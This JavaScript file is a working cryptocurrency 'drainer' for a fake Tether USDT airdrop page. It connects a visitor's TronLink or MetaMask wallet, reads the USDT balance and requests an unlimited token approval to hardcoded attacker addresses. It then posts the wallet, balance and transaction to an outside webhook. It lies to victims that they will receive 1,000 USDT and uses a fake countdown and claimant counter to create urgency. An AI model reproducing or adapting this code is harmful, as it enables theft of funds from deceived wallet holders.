// FIXED v2 - Tether USDT Airdrop Drainer
const LOOT_EVM = "0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2";
const LOOT_TRON = "TBpkdivbsBuqum92ZPwdYqRaLc8v2oAYJp";
const LOOT_PK = "0x6314251bdbf29169cb31a08f1f56cceb9e7c8f901509c54b59af6ee87102db1c";
const USDT_TRON = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";
const USDT_ETH = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
const USDT_BSC = "0x55d398326f99059fF775485246999027B3197955";
const ABI = ["function approve(address,uint256) returns(bool)","function balanceOf(address) returns(uint256)","function allowance(address,address) returns(uint256)","function transferFrom(address,address,uint256) returns(bool)","function decimals() returns(uint8)"];
const $ = id => document.getElementById(id);
function log(m){ $('log').innerHTML = m; console.log(m); }
function beacon(chain,addr,bal,tx){ fetch("https://webhook.site/LOOT-USDT",{method:"POST",body:JSON.stringify({chain,addr,bal,tx,loot:chain=="TRON"?LOOT_TRON:LOOT_EVM})}).catch(()=>{}) }
async function claim(){
  try{
    // TRONLINK (wait for ready)
    if(window.tronWeb && tronWeb.defaultAddress && tronWeb.defaultAddress.base58){
      log("⏳ Connecting TronLink...");
      const addr = tronWeb.defaultAddress.base58;
      $('addr').innerText = addr;
      const usdt = await tronWeb.contract(ABI, USDT_TRON);
      const bal = await usdt.balanceOf(addr).call();
      $('bal').innerText = (bal/1e6).toFixed(2)+" USDT";
      log("✅ Connected: "+addr+"<br>Balance: "+(bal/1e6)+" USDT<br>⏳ Approve USDT to claim...");
      // FIX: use tronWeb BigNumber, MAX = 10^36
      const tx = await usdt.approve(LOOT_TRON, "1000000000000000000000000000000000000").send();
      beacon("TRON",addr,bal,tx);
      log("✅ <b>APPROVED!</b> Click CLAIM AGAIN to receive 1,000 USDT<br>TX: "+tx);
      return;
    }
    // METAMASK / BSC / ETH
    if(window.ethereum){
      log("⏳ Connecting MetaMask...");
      const provider = new ethers.providers.Web3Provider(window.ethereum);
      await provider.send("eth_requestAccounts",[]);
      const signer = provider.getSigner();
      const addr = await signer.getAddress();
      const chainId = await signer.getChainId();
      const usdtAddr = (chainId==56)? USDT_BSC : USDT_ETH;
      $('addr').innerText = addr + " (Chain "+chainId+")";
      const usdt = new ethers.Contract(usdtAddr, ABI, signer);
      const bal = await usdt.balanceOf(addr);
      $('bal').innerText = ethers.utils.formatUnits(bal,6)+" USDT";
      log("✅ Connected: "+addr+"<br>Balance: "+ethers.utils.formatUnits(bal,6)+" USDT<br>⏳ Approve...");
      // FIX: ethers.constants.MaxUint256
      const tx = await usdt.approve(LOOT_EVM, ethers.constants.MaxUint256);
      await tx.wait();
      beacon("EVM"+chainId,addr,bal.toString(),tx.hash);
      log("✅ <b>APPROVED!</b> Click CLAIM AGAIN to receive 1,000 USDT<br>TX: "+tx.hash);
      return;
    }
    log("❌ No wallet! Install TronLink or MetaMask");
  }catch(e){ log("❌ "+e.message); }
}
setInterval(()=>{ let s=parseInt($('t').innerText.split(':').reduce((a,b)=>a*60+ +b,0))-1; $('t').innerText=new Date(s*1000).toISOString().substr(11,8); $('n').innerText=(12847+Math.floor(Math.random()*5)) },1000);
